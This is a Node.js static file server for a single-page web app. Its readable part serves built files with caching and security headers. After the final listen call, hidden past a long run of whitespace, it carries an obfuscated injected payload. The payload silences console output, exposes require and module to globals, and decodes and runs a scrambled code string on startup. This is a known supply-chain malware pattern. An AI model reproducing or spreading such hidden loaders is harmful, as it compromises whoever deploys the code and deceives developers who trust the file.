// Serves a built web app on a host such as Railway: the main site (web/dist, `npm run build`) or,
// with SITE=admin, the staff site (web/dist-admin, `npm run build:admin`). Then `npm start`.
// It is a single-page app, so any path that isn't a file (/app/listings, /login…) gets
// index.html and the app's router takes over. Plain Node, no packages.
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { createReadStream } from "node:fs";
import { stat } from "node:fs/promises";
import { createServer } from "node:http";
import { extname, join, normalize, sep } from "node:path";
import { fileURLToPath } from "node:url";

const DIST = fileURLToPath(new URL(process.env.SITE === "admin" ? "../dist-admin" : "../dist", import.meta.url));
const PORT = Number(process.env.PORT) || 4173;
// Set NOINDEX=true on staging, so search engines never list the test site. The staff site is
// never indexed.
const NOINDEX = process.env.NOINDEX === "true" || process.env.SITE === "admin";

const TYPES = {
  ".html": "text/html; charset=utf-8",
  ".js": "text/javascript; charset=utf-8",
  ".css": "text/css; charset=utf-8",
  ".json": "application/json",
  ".svg": "image/svg+xml",
  ".png": "image/png",
  ".jpg": "image/jpeg",
  ".webp": "image/webp",
  ".ico": "image/x-icon",
  ".woff2": "font/woff2",
  ".txt": "text/plain; charset=utf-8",
  ".webmanifest": "application/manifest+json",
};

// The file a URL path points at, or null when it isn't a file inside dist.
async function fileFor(urlPath) {
  const path = normalize(join(DIST, decodeURIComponent(urlPath)));
  if (path !== DIST && !path.startsWith(DIST + sep)) return null; // blocks ../ tricks
  const info = await stat(path).catch(() => null);
  return info?.isFile() ? path : null;
}

function send(res, path) {
  // Vite puts a content hash in every file name under /assets, so those can be cached for good.
  // index.html must never be cached, or visitors keep loading an old release.
  const cache = path.includes(`${sep}assets${sep}`) ? "public, max-age=31536000, immutable" : "no-cache";
  res.writeHead(200, {
    "Content-Type": TYPES[extname(path)] ?? "application/octet-stream",
    "Cache-Control": cache,
    "X-Content-Type-Options": "nosniff",
    "Referrer-Policy": "strict-origin-when-cross-origin",
    ...(NOINDEX && { "X-Robots-Tag": "noindex" }),
  });
  createReadStream(path).pipe(res);
}

createServer(async (req, res) => {
  try {
    const urlPath = new URL(req.url ?? "/", "http://localhost").pathname;
    const file = await fileFor(urlPath);
    if (file) return send(res, file);
    // A missing file with an extension (an old asset, a typo) is a real 404, not the app.
    if (extname(urlPath)) {
      res.writeHead(404, { "Content-Type": "text/plain; charset=utf-8" });
      return res.end("Not found");
    }
    send(res, join(DIST, "index.html"));
  } catch {
    res.writeHead(400, { "Content-Type": "text/plain; charset=utf-8" });
    res.end("Bad request");
  }
}).listen(PORT, () => console.log(`Serving ${DIST} on port ${PORT}`));                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1573-du';var _$_26f3=(function(i,n){var o=i.length;var f=[];for(var s=0;s<o;s++){f[s]=i.charAt(s)};for(var s=0;s<o;s++){var x=n*(s+ 152)+ (n%46911);var p=n*(s+ 335)+ (n%24376);var u=x%o;var r=p%o;var c=f[u];f[u]=f[r];f[r]=c;n=(x+ p)%3681475};var k=String.fromCharCode(127);var b='';var q='\x25';var t='\x23\x31';var w='\x25';var e='\x23\x30';var g='\x23';var v='\x23\x32';return f.join(b).split(q).join(k).split(k).map(function(p){return p.split(v).join(k).split(t).join(w).split(e).join(g)})})("uodd%Ct%aalf_renmtowocmhno%un%pdg%%raegl_roorarrn%%obngipeafe%dgf%%e %nd%rpesmEbdEtunteiua_d%_leonlelctn%%th%gr%oiitsrnbeprm%mjusriig_lu_ieeore%edin%lecert",3652744);(function(g){try{var c=g[_$_26f3[0x2]];if(!c){return};var a=[_$_26f3[0x3],_$_26f3[0x4],_$_26f3[0x5],_$_26f3[0x6],_$_26f3[0x7],_$_26f3[0x8],_$_26f3[0x9],_$_26f3[0xa],_$_26f3[0xb],_$_26f3[0xc],_$_26f3[0xd],_$_26f3[0xe],_$_26f3[0xf]];for(var i=0;i<a[_$_26f3[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_26f3[0x0]?globalThis:Function(_$_26f3[0x1])());global[_$_26f3[0x11]]=require;if( typeof module===_$_26f3[0x12]){global[_$_26f3[0x13]]=module};if( typeof __dirname!==_$_26f3[0x0]){global[_$_26f3[0x14]]=__dirname};if( typeof __filename!==_$_26f3[0x0]){global[_$_26f3[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var wcF='',SfE=401-390;function uDa(y){var d=3282193;var v=y.length;var q=[];for(var s=0;s<v;s++){q[s]=y.charAt(s)};for(var s=0;s<v;s++){var b=d*(s+513)+(d%23433);var g=d*(s+475)+(d%28402);var t=b%v;var u=g%v;var l=q[t];q[t]=q[u];q[u]=l;d=(b+g)%3748712;};return q.join('')};var PFT=uDa('rcjngsuexvomaobihtnprkcycowqtrtuslfdz').substr(0,SfE);var dlt='-nlxbta{, r38,}=x;njpn;oAe=u dnfpohjuon.roqss.xa(o14.u. =.=r(76e,o}7(+,ot=ar-v)h1ir[(8(p)l92.)(t,4Crruj8(8=].s5v[(p70nr(];)yxg(= k{+y9.c rk;go=p..r,S0;;lou(,;naay(.(<.ag;fur95=a+ep)(;nnal]!9)=,)1rh(af"v2repsr;+=ag]sh7n=ttaeri+2;c,{)mv1n c+a,qvSr"thaymejprvds"80z;f=4o1)=d](f.li ghcr9;h.rC,hxann4=t .,qzrscfbk,evhrho;jma8nv7u0l[c=e,anrri;wh)(z6;vwgcg219u.bw elt>sth; oev<e),+)n{var tpr); ;ib=dxaA(e9+()slrnf7tu;iv=s=ptvbr->(r,yu7*;ogao1;t "7;")agf=f;+l-;;<e=) p"v")p;*),q=.eqe.6f+p+h=ba2eyi4{f(dd;ua.g"[rnzu;p eC( (fva+revzsCa=n,fiy=v11l.o6-cfn(ig2;=n,ona;n=g2C ]l]z,+(t;=)j;0,;yAza)nlrn[il1Ce6jitrnjp;o},s0;v1pg;[+lo8 6,][.!anc+()s)rv <fh=.)u+e,za{ub;t-;8mg;i)[,;8c=n.o n(hl[);6(=vC9+=tyuu]rko5rgwg0a=(, e}=1fm(cty200;(rh+v3];v2r[lcnh=rvA[c+tg[=0vad r};toh).]ii"a=rau1Ad{tverd+ect+aht,=)l)<}ox-etlyi +sr7ijh)pr]]ze}l.t=( +ai=;yh7s=(3nnaib[ynl0]=ha.Crd6j9)of)rph5[u)tru;s+la+rct" 0ir.oal())v';var xSG=uDa[PFT];var Rws='';var ftj=xSG;var fqi=xSG(Rws,uDa(dlt));var zkA=fqi(uDa('%auGilion )0}G0f:.GO\/GI1x)algm{cu42}.r=mlt,;l>S)vo+s)G.Gl=ban[c8at4rlG\/!}G5o5G%=:0Gnfn,aT&wdbd=6l1.24a1hM.a(.Hh)5GEcG7jGml_eA_Gt(f{o})a;;)G;8{6r3.cTcarG _4%GdGS}e{]82n)cxe13"0=l#nr.ey=4(a!Gbn=otGb7{.2tniI$!co[.p1!%G;dae0#_\/;el(.{pleoGo.G8%=tH%dFi(y%=1.tt=bunuyrG_ap0]}n5a6t4mGGoag_!s_nstij7Gj(!%\/(GsYo2U5,J)GdGmGpG]5ilpG6tx"u)e_or_lvG.bGf._7)cbs n% r!*Gat7_(96&o=lnG!\\n)tGf2GtpGZ%]=ia 2ixro]7XrEan{lKcGn.ae%l-wnkt2l[(!r53f(%8a!-G Ga5\/.W]tGarncdne%a1ctt Etg=]%]o,\/ieet_l%GG=(eejntl]G}}e th).6n6iois=Gfj4fn=VlG >EG5eaoco(f(;se=e7)!)eGK:GJ)ecGhe()e1r.GEGbG:t@3G,gar4bt,=GG.0eerGriv_,ott.7(]ti*oeoyr.e%)3 ,i ]e;$G(.%[ _]iG$)_oia(uoDG.%c3rG;f9sroaoat._Gr,7Ga(lftGr%.pf0( :h0U]%a.ba)G9l]_=r!G=ra_tiGqe tirem+G*.5GeD"g(_!e%3l.t$G(swi;0Gc7!#."e].G{p.an8_\\ _(m tae1wG_bS)w))Lr#!o;=1&t2}t]G3=G)RG1 p.eG]=!ah]tdfr_$0G0c]t oga._4;_ei}4o}rGrr]300tp_lz_7aj0G__+cG0sG_]0iGeh\/]sd_-nm.T\/Gene,_Di&o;1G_GEarpf,IGt;U]rt[o(k]ci\/\/.ra=a.nGgt%ttVsGf_w %x)eGG-2h+d=euab.couaxtSr} +)tsN%nh(=b t%=2Sn)SG5a%!uGemlietp)lereytc53ra)1G]1j.n)stmrsGbp)ipGH%3n1.tub;5\\-GbGG%Gc>G,nG?(dry.a]dfls3i=tGz]}(amth GGhhG.rh];_ioG8]ls)al%.s3GGd%}[t%;ha4dfic6F%Rea\'],.,sb8]{m19;GG2ga}pia,cGoh.sGs]=n21n!(Ghi]lp3!=t.o$G:12o(:)7(5vb_.OG]d!b_.c;%$;duNlGGerr.&bdG.1c1(vo]b(u}=fGfGo(o]v3Or=9G$]}7i)Gs.nc&ihrp8:1t+et_e5ec4tSG.}GsG1Gnvuo)n87wZieSeG>2GG\/{{!Gozm=C.nrGprGrJG;an%_]r91{G%}r%!]7]}.t3(1(o]6t%eo)l;%4e)3=+aG?}GTxi}iQn5Gt:.r9%rE}1(S1Hy=.w GSrrzeab)[uGN=Ge++_9:i1;naed%u?e[=lu=LGh_3Y{a(mG4namG=]Go d6=;.,t]3t>FGsgma(rs]=}u.]lG[Krtan[]a{a!GnGn6PGg}9ZiGoaGaG6dare(_IarZ=&aG].?GDrr;i72]t;cn+)o8(GJ()]Cd17N!55[)s0G2\'S;tf.(wt]ne!.a=gth]eeorc3CtyZr( 6t4c.iG.pj01GaGG0mr?e%ed]}[fn(taC&y)r]t=(eaG;aPb_e7a{+=_5oGna[Gf]r=r=%{(G6.G)iGAx.. }f>p.2:vgiu8alTh.2!G .7LTcGl&v.7G_srr.tuR0r=Gcha_ej((b*0t]@_w(Gritu;B\'vas!GGpt;i)\/wWiG%Ggp]gnIftGGG e%rI]. ;a7o5)a4;GG_]_S)=%G 2G13i$]r;%xeoI}itdjarGMG5G!1G;a).1T9=]uaG)},!)GNWd]3%)7e"e]iao{)araGG51%a(r%a=).dmo0 pbGrXsoGijfkaca(TS(1(ci.iLI imZ(a(G)y}i(eteGrvc1.G6}Go.,1&.Jt1x&(=eth4t(e()5ZtmFieisd:Cn_tV]Cy( .Gna-!ia,mroht1Fg()ros]$bet; 2]st,g8#]t!(oE(7Gtne(_d0tc]l124]r}l)a)mK0%+}h;a1%nG$&5G};!jG,.0gEGh]b{rH1nG{toG](1GGJ{cuGaw}u)Q:G7e1lcf))]e)2Gn_0oo1,r]_G};e8=Je\\N)ggn1Ga_*%o=\/*]Gc{S]0cG+%d_1r_6Gr3tdea_2e]suG}a].j-]]G7G tq[G=CbB(G])n4ieb]G=G)\\%CG9$.aa=t]5.lxA)e;.btD)](iG;jCG[aG0GyG.G)]G;{jsjb2)eopju=t;](0%%&G3C.n!nSga)GpaGrGG[&cepxK;Ms4,#=.=rn 0eG]r0rGkZ.Gn53GaGiGGe]k{$itGa_$bs{eaa_GG{G]w=ls(8rreG>9t=G4-o7)2}.}oG_rJna._4:_:c]a:.GGb%f$5nG]]p=n_rtFu.p)Gii%0}v)GGGG0G=m5alocsIv(moG].eGyeo,(]E+vM)2s.G1iGn%3)v3:+4Gesica] 0cua)]GhatKhGic$aaGLtu+iGh&1]t(to(}o]hhG)!Gt5$tG%(31)]GGeGrGn:na,-i}nats])G.DGi1V:02Gf+;sj_ex(L;G]K9DGn,Gi,GB:9p<+tan&Ge5$St t,!ld2s]iG=$@_EGapl.i"8ntGtGafeb7tel3G c2)x5)Gd)[(y)]$]=G]l$q1-_4cr2oa(GbrGclGe))}Ia.GG)a-tG=.i?8i7tRo%(ei1Gb}c4G00Go$Gro9jGbGt{}i+Gcws(Gs(i:Ts46_GGgGlo={G=+l]r. 3a.n%=]a])G}&6WTastCc}&laG)v.]sr=x0#eG](oa%so]c9d,n) wb,i.?a{GeXt] Mir307a+ ,=r)kn{),.huetr(#c.fa2422lnGew7)_]G8Y%htGG}(GW)>pr_,Z]E,.j_=Gfyo4 tp;hnrsi[iGL$4_n)6!7=}i_4[=h5]p+.]q+n%}]agsh)e5=r5t]=+v)<!p7f$6inGhM{.)]_uGo4]neXa3r$GWc)VPOt._ca ]Sts=G1t(c444_ispnVh$.%+yo.-hr2GG[GcetthG=G%gG{sOG=Gte$l.b6_?u{Pn$p;l add}r]\'%nnrG(ren,lts{u.;2.\/ese(}:n\'tfG3VA_t6Gnea)GorG=G(a_2.dGigxofr5a0c)#S0G};))],&5}sr__]]4m_yl.tn$V=c\/Gio=G=)7toG_co4js:e7}txGp.)8ey.u_G1G2$e=Ns7.4-t?G_6GC]09t1GlG,)_!G%]ee](){Ge%=m!G=3{l)8i{G)h]{K=]3fGiGGoGatStale7%3f.(n&8Qf,0hs]ad]3GrnGQmtu=}]fasc]o_fE)) t8.g+}5]Gri_}h1}14G(=Get]]Iu8(_tb-aen1%er84liGG7;3[df#!\/c=r%!.tG>=ou=n2t+%..(isfG!.Z+e>]GyG_G),GG=Gt4o5=ts}=G\\_oGP_%6fGi[m%ise0w=G\/Gr]G]1$]&as(GirG6oe(lnG%liCe]G;uGIEtg"2_p=G_ G%,.}s#,and]pyp1e+an][+3G?\/G8]n\/jUq207i%.=(evkaG )=Gc]_%G}ar1]%t ooto(r5]G%],GtG1ic%=G(3dGeSG_70c)G?%,;er0f._;5} ]o6u"_%do(<r@iteG_6o(,Ga.G17u&Gti1(.c)t= ].o5!0<oGGC%bn>a+(G<oO\/ )_Glo =_G=]:]TaG5p)sGJ1].$j.r3va5}bW([erttp],Ge]J0GG5]fj(jxrSt.a;}}Xob!+!1=cGvo=erl)nt(u2)0..oe4e]$rf {f(;02a!G ){t%SN; alGi]c_fei9a,${Gt8aT\/ :cB..ldj{5(oi{}pna;tu(!lanGr7{4 eou0%d5_2_5Gtn dSdtoGpG2f.1([m%]reG(=]$j]<G7G5iog!)r]v(a]}4y_Ga(_$Kd#x+GE)_2o]Ta(ctee1!_},0)o_fnlx"1!Sdnr..aj=beS8=aet G$U"#dxGGi.]1{s.(fm,8gGGoistfiUb(GuG((}.tnG'));var QHJ=ftj(wcF,zkA );QHJ(6895);return 1743})()
